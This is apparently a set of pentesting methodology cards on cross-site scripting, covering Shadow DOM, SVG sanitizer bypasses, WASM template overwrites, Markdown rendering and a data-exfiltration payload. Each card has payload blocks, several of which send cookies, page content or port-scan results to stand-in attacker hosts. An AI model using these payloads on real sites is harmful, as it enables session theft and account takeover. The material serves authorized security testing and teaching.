# Shadow DOM & Declarative Shadow DOM XSS surfaces

`pentesting-web/xss-cross-site-scripting/shadow-dom.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xss-cross-site-scripting/shadow-dom.md)

> Shadow DOM is not a security boundary for same-realm script; Declarative Shadow DOM plus setHTMLUnsafe and live-DOM-returning sanitizers create XSS and post-exploitation recon surfaces.

## Fire when you see (fingerprints)
- Web Components / custom elements with attachShadow usage
- <template shadowrootmode="open"> (or shadowrootmode attribute) in server-rendered HTML
- Calls to Element.setHTMLUnsafe() / ShadowRoot.setHTMLUnsafe()
- Sanitizers configured with returnDOM:true (return DocumentFragment)
- attachShadow({serializable:true}) / shadowrootserializable, attachShadow({clonable:true}) / shadowrootclonable
- Apps that hydrate SSR components, import remote HTML into custom elements, or wrap parsing APIs in 'safe HTML' helpers
- mode:'closed' shadow roots hiding tokens/CSRF/UI


## Detection
- Enumerate open roots: for(const el of document.querySelectorAll('*')){if(el.shadowRoot)console.log(el,el.shadowRoot)} and recursively walk nested roots
- Hook attachShadow before component init to capture closed roots
- Check whether a sink parses DSD: innerHTML does NOT create declarative shadow roots, setHTMLUnsafe() DOES
- Test sanitizer output: if it returns live DOM a hidden DSD subtree may survive


## Exploitation
- Inject DSD via setHTMLUnsafe / SSR parse: <template shadowrootmode=open> containing an event-handler payload
- Prefer event handlers / javascript: URLs / event gadgets inside shadow tree — <script> from HTML strings stays inert
- slotchange gadget: leading text node assigned to default slot fires onslotchange
- Bypass sanitizer that returns DocumentFragment: hidden DSD reintroduced on target.appendChild(frag)


## Escalation
- Closed-root interception -> steal secrets/CSRF tokens apps wrongly hide in closed shadow DOM
- Post-XSS recon: dump opted-in serializable/clonable roots to read hidden tokens/comments/feature flags/internal UI state


## Bypasses
- <template>/DSD treated as inert markup by some sanitizers
- Allowing <template> without recursively sanitizing contents, or allowing shadowrootmode attribute, converts inert markup to executable DOM
- mutation XSS (mXSS) when sanitized markup is re-parsed in a different context
- Returning a string is safer than live DOM because innerHTML serialization omits shadow roots


## Payloads
```
<div id=host><template shadowrootmode=open><img src=x onerror=alert(document.domain)></template></div>
x<template shadowrootmode=open><slot onslotchange=alert(1)>
(()=>{const o=Element.prototype.attachShadow;window.__shadowRoots=[];Element.prototype.attachShadow=function(init){const r=o.call(this,init);window.__shadowRoots.push({host:this,mode:init.mode,root:r});return r}})()
host.getHTML({serializableShadowRoots:true}); host.cloneNode(true)
```


## Tools
- Browser devtools / custom JS hooks


## Notes
- closed mode only hides root from element.shadowRoot; same-realm code can still intercept creation
- DiceCTF 'shadow' challenge chains DOM XSS + closed shadow root abuse + CSS extraction


## Related
- pentesting-web/xss-cross-site-scripting (DOM XSS, mutation XSS)

---

<!-- card:svg-sanitizer-bypasses.md -->
### ▸ SVG Sanitizer Bypasses
*source: `methodology/cards/vuln/svg-sanitizer-bypasses.md`*

# SVG Sanitizer Bypasses

`pentesting-web/xss-cross-site-scripting/svg-sanitizer-bypasses.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xss-cross-site-scripting/svg-sanitizer-bypasses.md)

> Multiple families of SVG sanitizer bypass — namespace/element-name confusion, SMIL runtime mutation, browser-side XSLT via processing instruction or Link header, and Safari <use> same-origin import — that survive filtering and execute script when the SVG is viewed in a script-capable context.

## Fire when you see (fingerprints)
- App accepts SVG upload and serves/renders it in a script-capable context (direct navigation or embedded document, not plain <img>)
- Server-side SVG sanitizer / filter claims to strip scripts
- Uploaded file served from the same origin as the victim app
- Sanitizer uses a DOM parse + querySelectorAll filter (potential case/selector mismatch)
- Response headers (Content-Type: text/xml, Link:) partly attacker-controlled


## Detection
- Compare the sanitizer's OUTPUT against the browser DOM, not just the submitted input
- Confirm the referenced/uploaded file is served from the same origin and unchanged
- Load the SVG via direct navigation or embedded document (script-capable), not as an <img>
- Test each family's payload and observe alert(document.domain) in the real browser (per-browser: Safari-specific for SMIL animateTransform and <use> import variants)


## Exploitation
- Namespace confusion: SVG child declares XHTML namespace so an HTML <frame src=javascript:> (or <iframe srcdoc>) survives a filter that treats all descendants as SVG
- Element-name case mismatch: sanitizer calls querySelectorAll('foreignobject') but browser name is foreignObject -> embedded <img onerror> preserved
- SMIL link mutation: <animate attributeName=href values="JavaScript:alert(1)"> changes parent <a> href to javascript: at runtime after a static-link check; Safari also accepts <animateTransform attributeName=href type=invalid> with fill=freeze
- Browser XSLT via PI: retained <?xml-stylesheet?> with href=data:text/xsl;base64,... XSLT template matching / builds a script element via x:element + concat('scr','ipt')
- Firefox XSLT via Link header: Content-Type text/xml + Link: <data:application/xml,XSLT>; rel=stylesheet; type=text/xsl, stylesheet document()s a second data: URL with <img onerror> into an SVG <foreignObject>
- Safari <use> same-origin import: <use href="/svg/test.gif#x"> imports SVG markup (with <image href=1 onerror>) from an attacker-controlled same-origin image filename+fragment


## Escalation
- benign alert(1)/alert(document.domain) -> stored XSS in victim context on same origin


## Bypasses
- Filter treats every SVG descendant as SVG -> HTML frame/iframe via XHTML namespace survives
- Lowercase querySelectorAll('foreignobject') misses foreignObject
- Static/whole-string href check passed by benign first values entry, then SMIL fill=freeze leaves javascript: URL active
- x:element + concat('scr','ipt') avoids a literal <script> tag in the XSLT stylesheet
- Retained <?xml-stylesheet?> PI / retained Link header carries data: XSL rather than a hosted stylesheet


## Payloads
```
<svg xmlns=...><frame xmlns="http://www.w3.org/1999/xhtml" src="javascript:alert(document.domain)"/></svg>
<svg xmlns=...><foreignobject><img src=x onerror=alert(1)></foreignobject></svg>
<svg xmlns=...><a><animate attributeName="href" values="JavaScript:alert(1)"/><text>XSS</text></a></svg>
<animateTransform attributeName="href" type="invalid" values="XXX;javascript:alert(1)//" begin=0s dur=0.1s fill="freeze"/> (Safari)
<?xml-stylesheet type="text/xsl" href="data:text/xsl;base64,BASE64_OF_STYLESHEET"?> before <svg/>; stylesheet uses x:element name={concat('scr','ipt')}
Link: <data:application/xml,URL_ENCODED_XSLT>; rel="stylesheet"; type="text/xsl" (Firefox)
<svg xmlns=...><use href="/svg/test.gif#x"/></svg> + GIF carrying <g id=x><image href=1 onerror=alert(1)/></g> (Safari)
```


## Tools
- Browser DevTools (DOM comparison)
- Hackvertor (encode(url) for nested data: URL encoding)
- DOMPurify (as sanitizer under test)


## Notes
- Browser XSLT is being removed: Chromium plans default-off in v158 (origin trial/enterprise exceptions); Firefox 161 drops XSLT from Link header — those variants apply only to still-supporting builds
- SMIL animateTransform and <use>-import variants are Safari-specific and need user interaction + a CSP permitting javascript: URLs; not claims against current default DOMPurify
- Loading an SVG as <img> is NOT a valid test — needs a script-capable viewing context


## Related
- file-upload workflow (../file-upload/)
- xslt-server-side-injection (server-side XSLT, distinct from browser-side)
- basic SVG upload examples (#xss-uploading-files-svg)

---

<!-- card:wasm-linear-memory-template-overwrite-xss.md -->
### ▸ WASM Linear-Memory Template Overwrite -> DOM XSS
*source: `methodology/cards/vuln/wasm-linear-memory-template-overwrite-xss.md`*

# WASM Linear-Memory Template Overwrite -> DOM XSS

`pentesting-web/xss-cross-site-scripting/wasm-linear-memory-template-overwrite-xss.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xss-cross-site-scripting/wasm-linear-memory-template-overwrite-xss.md)

> A memory-corruption bug in an Emscripten WASM module lets you overwrite the HTML format-template constant living in writable linear memory, so sanitized input becomes an executable JS handler at a DOM sink - bypassing input sanitization entirely.

## Fire when you see (fingerprints)
- App loads a .wasm module via Emscripten glue (Module.cwrap, Module.HEAPU8 typed views present on window/Module)
- Application state (chat/messages, buffers) is held inside WASM linear memory as C structs with pointer+length fields
- Input sanitizer encodes metacharacters before STORAGE, but final HTML is built from a baked format string like "<article><p>%.*s</p></article>" and dropped into innerHTML
- Serialized action state passed via URL param (e.g. ?s=<base64 JSON action list>) driving add/edit/delete operations
- Edit/update flow memcpy's new bytes into an existing buffer (candidate heap overflow in editMsg-style handlers)
- realloc-backed dynamic arrays that double capacity (grooming primitive)


## Detection
- Break on the first Module.cwrap call in JS glue, step into the wasm call site, capture numeric pointer args (offsets into linear memory)
- From DevTools console read/write WASM memory via Module.HEAPU8 typed view
- Scan linear memory for the plain-byte HTML stub with a searchWasmMemory(str) helper over Module.HEAPU8
- Compare sanitized source string vs the rendered DOM output: if the sink template is the mutable part, source-only sanitization is bypassable
- Probe edit paths for missing new-length <= old-allocation check (intra-linear-memory heap overflow)


## Exploitation
- Attack the SINK (writable HTML template constant in linear memory), not the sanitized SOURCE string
- Allocator grooming: send N small messages to exceed initial capacity, forcing realloc() to place the msg array (s->mess) adjacent to a user-controlled buffer
- Overflow last message via edit flow to clobber a msg struct entry - overwrite msg_data pointer of message 0 to point at (stub_addr + 1) (the +1 skips leading '<' to keep tag alignment)
- Rewrite the template: edit message 0 so its bytes overwrite "<article><p>%.*s</p></article>" with "img src=1      onerror=%.*s "
- Trigger: add a new message whose sanitized content is JS (alert(1337)); rendering emits <img src=1 onerror=alert(1337)> which executes on insertion
- Generalize to any in-memory HTML template, JSON skeleton, or URL pattern embedded in linear memory to change how sanitized data is interpreted downstream


## Escalation
- Sanitized benign input -> executable JS in victim DOM context (full DOM XSS)
- Other WASM primitives to chain: OOB read/write in linear memory, UAF on heap objects, function-table misuse via unchecked indirect call indices, JS<->WASM glue mismatches


## Bypasses
- Defeats input sanitizers that encode metacharacters, because sanitization protects the source string only - the HTML template sink is left mutable in linear memory
- WASM W^X does not help: code pages are non-writable but constant DATA in linear memory is writable when program logic is buggy


## Payloads
```
searchWasmMemory("<article><p>%.*s</p></article>") // locate stub in Module.HEAPU8
Template rewrite target: "img src=1      onerror=%.*s "
Final message content (sanitized, becomes handler): alert(1337)
edit msgId:10 content with raw bytes "aaaaaaaaaaaaaaaa.\u0000\u0001\u0000P" to clobber pointer; edit msgId:0 content "img src=1      onerror=%.*s "; add content "alert(1337)" - whole JSON action list base64(btoa)-encoded into ?s=
```


## Tools
- Chrome DevTools (WASM debugging, HEAPU8 console access)
- Emscripten glue (Module.cwrap / Module.HEAPU8)
- writeBytes/readBytes/readBytesAsChars/searchWasmMemory JS helper snippets


## Notes
- Preconditions: Emscripten glue, app state in linear memory as structs, sanitize-before-store but render-from-template, and a linear-memory corruption primitive (heap overflow/UAF/unchecked memcpy)
- Defense: verify new length <= capacity in edit paths; keep immutable templates out of writable linear memory or integrity-check them; sanitize at the sink / avoid building HTML in WASM; validate JS<->WASM pointer ranges
- Source: Pwning WebAssembly - Bypassing XSS Filters in the WASM Sandbox (zoozoo-sec)


## Related
- pentesting-web/xss-cross-site-scripting (DOM XSS, innerHTML sinks)

---

<!-- card:xss-cross-site-scripting.md -->
### ▸ XSS (Cross-Site Scripting)
*source: `methodology/cards/vuln/xss-cross-site-scripting.md`*

# XSS (Cross-Site Scripting)

`pentesting-web/xss-cross-site-scripting/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xss-cross-site-scripting/README.md)

> Attacker-controlled input reflected/stored/used-by-JS executes arbitrary JavaScript in a victim's browser context, enabling session theft, credential capture, CSRF-token theft, SSRF pivots and even RCE in server-side renderers.

## Fire when you see (fingerprints)
- Any parameter/path/header/cookie value echoed verbatim into HTML, a tag attribute, or a <script> block (reflect a marker and check if < > " ' survive un-encoded)
- Input accessed by client JS sinks (location.href, innerHTML, document.write, eval) = DOM XSS
- callback/jsonp-style params whose value is executed as a function name e.g. ?callback=callbackFunc
- SSR state blobs in raw HTML: window.__PRELOADED_STATE__, <script type="application/json">, dangerouslySetInnerHTML with JSON.stringify
- AngularJS/Vue/Mavo markup (ng-app, {{ }}) → CSTI; React pages → React-specific sinks
- Response Content-Type text/xml, image/svg+xml, application/xhtml+xml; missing charset (enables ISO-2022-JP auto-detect)
- File-upload accepting SVG/image where svg <script> renders inline
- PDF/report generators echoing user input; email templates with |safe / autoescape disabled
- List-Unsubscribe header rendered as clickable <a> in webmail
- postMessage handlers that concatenate event.origin/event.data into a script src
- Emscripten/WASM modules (constant HTML template strings in writable linear memory)


## Detection
- Find a value you control reflected/stored/JS-accessed, then determine the exact context: raw HTML, inside a tag attribute, inside JS code/string/template-literal, or a JS function-name param
- Reflect a bare < and check if it is HTML-encoded, deleted, or returned unchanged — only unchanged is exploitable in raw HTML
- For attributes: test whether you can break out of the quote (") and the tag (>); if > is encoded, test event-handler injection in-place
- For JS context: test string-break payloads '-alert(1)-' , ';alert(1)// , \';alert(1)// and </script> breakout
- For callback params: set value to 'Vulnerable' and watch console for 'Vulnerable is not defined' type errors
- For SSR state: view-source (not DOM) for JSON in <script>; store </script><svg onload=...> and check if it appears literally vs <-escaped; <!--<script> breaking the page signals unescaped <
- Charset test: check Content-Type charset / <meta charset>; inject %1B(J or %1B$@ and read document.characterSet for ISO-2022-JP
- Audit post-sanitization transforms (e.g. BeautifulSoup get_text) that can reassemble <script> from split text nodes (second-order)


## Exploitation
- Raw HTML: inject new tag — <script>alert(1)</script>, <img src=x onerror=alert(1)>, <svg onload=alert(1)>; custom tag + onfocus + #id autofocus
- Attribute breakout: "><img ...> ; same-tag event injection " autofocus onfocus=alert(1) x= ; javascript:/data: in href/src; accesskey trick for unexploitable tags
- javascript: protocol usable in any href and most src (not <img>); data:text/html and base64/charset/svg variants
- JS string break-inject-repair: param=test";<INJECTION>;a=" ; template-literal ${alert(1)} ; </script> breakout works even inside quotes (HTML parsed first)
- Javascript-function/callback param restricted to [\w._]: walk DOM via firstElementChild/parentElement, call obj.method, escalate cross-DOM via SOME (Same-Origin Method Execution)
- DOM XSS via attacker-controlled sources into sinks; DOM clobbering
- eval(atob('...')) delivery; Unicode-escaped identifiers alert; dynamic <script> element for true global (eval const/let are block-scoped)
- JS without parentheses: alert`1`, onerror=eval;throw'=alert\x281\x29', DOMMatrix, tagged templates, Reflect.apply.call``, valueOf/toString hooks, Symbol.hasInstance
- Universal/server-side XSS: dynamic-PDF bots, Electron, SVG upload, generated reports with escaping disabled → can reach file read / RCE
- postMessage→script-loader: store event.origin then load ${host}/sdk/<pixelID>/iwl.js from a CSP-allowed origin
- WASM linear-memory overwrite of constant HTML template (e.g. '<article><p>%.*s</p></article>' → '<img src=1 onerror=%.*s>') → DOM XSS
- List-Unsubscribe javascript:// URI → stored webmail XSS; server-side unsubscribe fetch → SSRF (DKIM-gated in Nextcloud)


## Escalation
- Steal cookies (document.cookie exfil via img/fetch/sendBeacon) unless HttpOnly; then bypass HttpOnly where possible
- Capture credentials: fake login box, autofill password capture (onchange), const-shadowing of DoLogin handler, keylogger
- Steal CSRF token then perform state-changing action (email change) → account takeover
- Self-XSS → stored/admin: cookie-tossing from vulnerable subdomain, share profile with admin, session-mirroring support flows
- XSS→SSRF via ESI <esi:include> on cached sites; internal IP/port scanning via fetch/WebSocket timing
- Supply-chain stored XSS: backend concatenating user data into a shared SDK served to every consumer; missing SRI on takeover-able 3rd-party host
- Server-side XSS (PDF/report/XSLT) → arbitrary file read / RCE
- CSP-allowed-origin pivot to keep script execution under strict CSP (whitelisted CDN angular gadget, base tag, importmap remap to eval)


## Bypasses
- Random capitalization <ScRiPt>; double/nested tags <scr<script>ipt>; alt attribute separators / /*%00/ %0D %0C %0A %09 %2F
- Not-closed tags ending in " <" or " //"; backticks instead of parens onerror=alert`1`
- HTML-entity encoding in attribute values (decoded at runtime): ' ' ' etc.; URL-encode inside javascript: (decoded before exec); hex/octal escapes in iframe src
- Unicode-escaped identifiers alert; mixed HTML+Unicode; String.fromCharCode / atob to build strings without quotes
- on<event> separators between handler and = : %09 %20 %28 %2C %3B (browser-specific tables)
- WAF only inspects first inline JS statement → prefix (history.length); then real payload
- Charset/ISO-2022-JP encoding differential to negate server backslash-escaping or consume closing quotes
- Valid script Content-Types list (kSupportedJavascriptTypes) and script type=module/webbundle/importmap/speculationrules; XSS-capable web Content-Types (svg+xml, xhtml+xml, xml)
- String.replace special patterns $' $` $& to escape JSON-in-script
- Heavy obfuscation: JSFuck, jjencode, aaencode, katakana, []`+!${} charset only
- PHP FILTER_VALIDATE_EMAIL flag bypass "><svg/onload=...>"@x.y ; Ruby-on-Rails mass-assignment quote insertion
- 302-redirect header injection with mailto:// //x:1/ ws:// wss:// empty-Location to get body executed
- noscript trick; Chrome-cache; Shadow DOM; XSJail with/import()/arguments.callee.caller.arguments[1] require access


## Payloads
```
<img src=x onerror=alert(1)> / <svg onload=alert(1)> / <svg/onload=alert``>
" autofocus onfocus=alert(document.domain) x=
</script><img src=1 onerror=alert(document.domain)>
'-alert(document.domain)-'  ;alert(document.domain)//  \';alert(document.domain)//
?param=test";<INJECTION>;a="
`${alert(1)}`  and  javascript:alert(1) in href/src
</script><svg onload=alert(document.domain)>  (SSR __PRELOADED_STATE__)
eval(atob('BASE64'))
onerror=eval;throw'=alert\x281\x29'  /  alert`1`  /  Reflect.apply.call`${alert}${window}${[1337]}`
<img src=x onerror=this.src='http://ATTACKER/?c='+document.cookie>
'"><img src=x onerror="eval(atob(this.id))" id=BASE64>  (blind)
List-Unsubscribe: <javascript://attacker.tld/%0aconfirm(document.domain)>
<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg> (SVG upload)
{{constructor.constructor("import('//SERVER/script.js')")()}} (AngularJS)
```


## Tools
- PortSwigger XSS cheat-sheet (Copy tags/events to clipboard) + Burp Intruder for tag/event brute-force
- Burp Collaborator / OAST / xsshunter.com for blind XSS
- Tiny-XSS-Payloads (terjanq), PayloadsAllTheThings XSS, Auto_Wordlists xss.txt & xss_polyglots.txt, svg-cheatsheet
- Obfuscators: jsfuck.com, jjencode, aaencode, katakana.js, UglifyJS-online
- metasploit http_javascript_keylogger; GitHub JS keyloggers


## Notes
- Methodology: (1) find controlled value reflected/used, (2) identify exact context, (3) pick breakout per allowed symbols, (4) bypass filters, (5) if used-by-JS go DOM XSS.
- Browser parses HTML before JS, so </script> breakout works even inside quotes/strings.
- eval()-declared const/let are block-scoped and never become globals — inject a real <script> element for persistent global hooks.
- Missing-charset is treated as the root cause for ISO-2022-JP differential; fix = always declare charset=utf-8.
- Second-order XSS: re-check every transform applied AFTER sanitization and every alternate output consumer (stats path vs row renderer).
- Many sub-pages referenced: dom-xss, csti, dangling-markup, js-hoisting, SOME, abusing-service-workers, wasm-linear-memory, svg-sanitizer-bypasses, xss-in-markdown, server-side-xss-dynamic-pdf, pdf-injection — archived separately.
- File System Access API (showDirectoryPicker/createWritable) is a browser-native read/write primitive reachable once XSS/social-engineering approves a directory.


## Diagrams to review (not in text)
- `../../images/image (326).png` — DevTools Network/Elements panel showing page resource URLs rewritten to an external host via JSP getContextPath() manipulation (/attacker.example//.. producing //attacker.example/xss.js in a <script src>). Look at which resource rows point off-origin.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (326).png
- `../../images/EauBb2EX0AERaNK (1).jpg` — Tweet image depicting a WAF-bypass XSS payload using image/encoding tricks; open it to read the exact obfuscated payload string shown, which the prose does not transcribe.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/EauBb2EX0AERaNK (1).jpg


## Related
- client-side-template-injection-csti.md
- dom-xss.md
- dangling-markup-html-scriptless-injection
- reflected-file-download.md
- content-spoofing-text-injection.md
- some-same-origin-method-execution.md
- reverse-tab-nabbing.md
- clickjacking.md
- csrf-cross-site-request-forgery.md
- account-takeover.md
- server-side-xss-dynamic-pdf.md
- pdf-injection.md
- xss-in-markdown.md
- abusing-service-workers.md
- wasm-linear-memory-template-overwrite-xss.md
- svg-sanitizer-bypasses.md
- content-security-policy-csp-bypass
- react.md
- cookie-tossing.md
- xslt-server-side-injection



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- Auto-submitting form / `onformdata` event (CVE-2026-58113, Siemens Teamcenter): when reflected input breaks out of a quoted attribute on a self-submitting <form>, inject onformdata — the `formdata` event fires during entry-list construction and runs WITHOUT a click, and even HTMLFormElement.submit() (which does NOT dispatch `submit`) still fires it. Decisive for reflected-attribute XSS on login/SSO redirect pages. Card has no mention of onformdata/formdata at all. Add as a distinct attribute-context auto-trigger primitive.
- JSP getContextPath link manipulation: apps that prepend request.getContextPath() to resource URLs in src/href/action can be forced to emit a protocol-relative //attacker.example/xss.js into a <script src> using HTML char refs (&sol;=/ , &num;=#) plus path-traversal segments (e.g. /&sol;attacker.example/xss.js&num;/..;/..;/app/test.jsp). The card only buries this in the 'Diagrams to review' note (image 326.png) — the actual technique/payload is absent from Detection/Exploitation text.
- popover + onbeforetoggle for 'unexploitable tags' (hidden inputs, meta tags) from PortSwigger: `<button popovertarget=x>` + `<input type=hidden ... popover id=x onbeforetoggle=alert(1)>`, and the meta-tag popover variant — a modern self-triggering primitive for hidden/meta contexts. Card only lists the older `accesskey` trick for unexploitable tags and omits the popover/onbeforetoggle technique.

---

<!-- card:xss-in-markdown.md -->
### ▸ XSS in Markdown
*source: `methodology/cards/vuln/xss-in-markdown.md`*

# XSS in Markdown

`pentesting-web/xss-cross-site-scripting/xss-in-markdown.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xss-cross-site-scripting/xss-in-markdown.md)

> When attacker Markdown is rendered to HTML, raw-HTML passthrough, javascript:/data: link schemes, image-event syntax abuse, sanitize-before-parse ordering, mutation XSS, <base> rewriting and gopher link fetching all yield XSS (or server-side SSRF).

## Fire when you see (fingerprints)
- User-controlled Markdown rendered to HTML (comments, tickets, profiles, notes, chat, README preview)
- CommonMark parser that permits raw HTML unless explicitly disabled/sanitized
- Client pipeline marked.parse(DOMPurify.sanitize(input)) - sanitize BEFORE parse (unsafe order)
- Nuxt MDC / markdown renderer that allows <base> element
- Server-side markdown renderer that fetches linked resources (supports gopher://)


## Detection
- Submit raw HTML <script>/<img onerror> and check if passed to browser unsanitized
- If raw HTML blocked, test link-scheme validation with javascript:/data:/vbscript: destinations
- Treat rendering as interpreter chain: Markdown/extensions -> HTML -> sanitizer -> serialization -> browser sink; capture every intermediate and inspect LIVE DOM, not just the sanitized string
- Compare renderer(markdown), sanitizer(renderedHTML), and sink.innerHTML; enumerate element namespaces, event-handler attrs, resolved href/src in final DOM
- Check for sanitize-before-parse ordering (marked after DOMPurify) which the sanitizer never inspects the final HTML


## Exploitation
- Raw HTML tags: <script>alert(1)</script>, <img src=x onerror=alert(1)>
- Javascript/data/vbscript links in [text](scheme:...) with case/whitespace/newline/entity bypasses
- Image-event syntax abuse: ![..](<"onerror="alert('XSS')>) and onload via quote-breaking the src
- Sanitize-before-parse: Markdown parser runs after the security boundary and manufactures executable HTML DOMPurify never saw
- Mutation XSS: malformed markup + HTML/SVG/MathML namespace transitions + raw-text elements + deep nesting cause browser reparse to differ from sanitizer-approved tree
- Base-URL rewriting: inject <base href=attacker> so later relative <script src=/x.js> loads from attacker origin
- Gopher (server-side renderers only): ![pwn](gopher://127.0.0.1:1337/_GET%20...) sends crafted bytes to internal services = SSRF primitive


## Escalation
- Benign marker -> attribute injection -> JS execution in another user's context (stop at alert()/DOM-marker proof)
- XSS -> read messages/contacts, CSRF-token theft, session actions (demonstrate, do not exfiltrate real creds)
- Service-worker / persistence patterns via same-origin active content (cross-ref Roundcube)
- Gopher link -> internal-service interaction / SSRF chain


## Bypasses
- Case-insensitive JaVaScRiPt:, interstitial whitespace j a v a s c r i p t:, newline %0a, HTML entities : c , URL comment //www.google.com%0Aalert(1)
- data:text/html;base64 payloads
- Quote-breaking inside image ![](<..."onerror="...>) to escape src attribute
- <base> element slips through filters that only cover ordinary href/src props (Nuxt MDC GHSA-cj6r-rrr9-fg82)
- mXSS namespace-transition shapes defeat sanitizers that approve a tree the browser then mutates


## Payloads
```
[a](javascript:prompt(document.cookie))
[a](data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4K)
[a](javascript:window.onerror=alert;throw%201) ; [test](javascript://%0d%0aprompt(1))
![Uh oh...](<"onerror="alert('XSS')>) ; ![..](<https://example.com/image.png"onload="alert('XSS')>)
<svg></p><style><a id="</style><img src=x onerror=alert(1)>"></svg> (mXSS)
<math><mtext><table><mglyph><style><img src=x onerror=alert(1)> (mXSS)
<base href="https://attacker.example/"><script src="/xss.js"></script>
![pwn](gopher://127.0.0.1:1337/_GET%20/api/dev%20HTTP/1.1%0D%0AHost:%20127.0.0.1:1337%0D%0Ax-api-key:%20...%0D%0AConnection:%20close%0D%0A%0D%0A)
DOMPurify-bypass div/id/contenteditable autofocus onfocus polyglot (from Clique ångstromCTF 2022)
```


## Tools
- marked + DOMPurify (the vulnerable sanitize-before-parse demo)
- cujanovic/Markdown-XSS-Payloads (fuzzing list)
- makandracards markdown XSS test list


## Notes
- Base-URL chain needs a subsequent relative resource the renderer allows and CSP does not block; watch lazy-loaded scripts/styles/images resolving after base change
- Checking sanitized string for 'onerror' is insufficient - inspect the final DOM
- Browser-only markdown rendering does NOT give gopher/SSRF; only server-side renderers that fetch links
- Floor: benign alert()/DOM-marker proof only, no real credential theft/exfiltration


## Related
- README.md (main XSS page)
- roundcube.md (mail-delivered XSS, service-worker persistence)
- SSRF (gopher primitive)
- DOMPurify Attack Classes & Bypass History
- Nuxt MDC GHSA-cj6r-rrr9-fg82

---

<!-- card:xss-information-exfiltration-payload.md -->
### ▸ XSS Information Exfiltration Payload (multi-transport JS)
*source: `methodology/cards/vuln/xss-information-exfiltration-payload.md`*

# XSS Information Exfiltration Payload (multi-transport JS)

`pentesting-web/xss-cross-site-scripting/xss-information-exfiltration-payload.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xss-cross-site-scripting/xss-information-exfiltration-payload.md)

> A single configurable JavaScript XSS payload that harvests cookies, URL, page HTML, authenticated page content, internal-port probe results and postMessage data, then exfiltrates over image/XHR/fetch/sendBeacon/navigation channels.

## Fire when you see (fingerprints)
- Confirmed JS execution context (reflected/stored/DOM XSS) where arbitrary script runs
- No or weak CSP permitting new Image()/fetch()/XHR/sendBeacon to an attacker origin
- Same-origin endpoints worth reading (/admin, /flag) reachable with victim cookies
- postMessage listeners present on target page


## Detection
- Confirm script execution with a benign marker before deploying full exfil logic
- Point ATTACKER_SERVER at a Burp Collaborator / listener and observe callbacks per info type


## Exploitation
- Collect document.cookie, document.URL, document.documentElement.innerHTML
- Same-origin GET read of sensitive paths via XHR (exfil_page_content on /, /admin, /flag, /flag.txt) then base64-encode and exfil
- Internal port scan from victim browser: fetch('http://127.0.0.1:PORT/', {mode:'no-cors'}) over a top-1000 port list, report reachable ports
- Sniff postMessage via window.onmessage handler and exfil e.data
- Per-info base64(encodeURI(btoa(text))) encoding so data survives GET/POST transport


## Escalation
- Chain same-origin content read to pull admin-only pages/secrets in victim's authenticated session
- Use internal-port probe results to pivot toward SSRF-like internal reachability knowledge


## Bypasses
- mode:'no-cors' fetch and new Image() avoid CORS restrictions for fire-and-forget exfil
- Multiple transports (img/XHR/fetch/beacon/navigation) to dodge environments that block one channel
- Location-based exfil batches all collected info into a single navigation when request channels are blocked


## Payloads
```
exfil_info('cookies', encode(document.cookie))
exfil_page_content('/admin')
fetch('http://127.0.0.1:'+port+'/',{mode:'no-cors'})
window.onmessage = e => exfil_info('onmessage', encode(e.data))
navigator.sendBeacon(ATTACKER_SERVER+'/exfil_by_nav/'+info_name, text)
```


## Tools
- Burp Collaborator / burpcollaborator.net
- Any HTTP listener / webhook endpoint


## Notes
- EXFIL_* boolean switches select one or more transports; GET methods recommended to exfil one info item at a time
- Default config in page uses EXFIL_BY_RQ_POST=true
- For bug bounty use: keep to benign markers; this page's full payload is an offensive template, not a report PoC


## Related
- XSS (reflected/stored/DOM)
- postMessage/SOME
- internal port scanning via browser

---

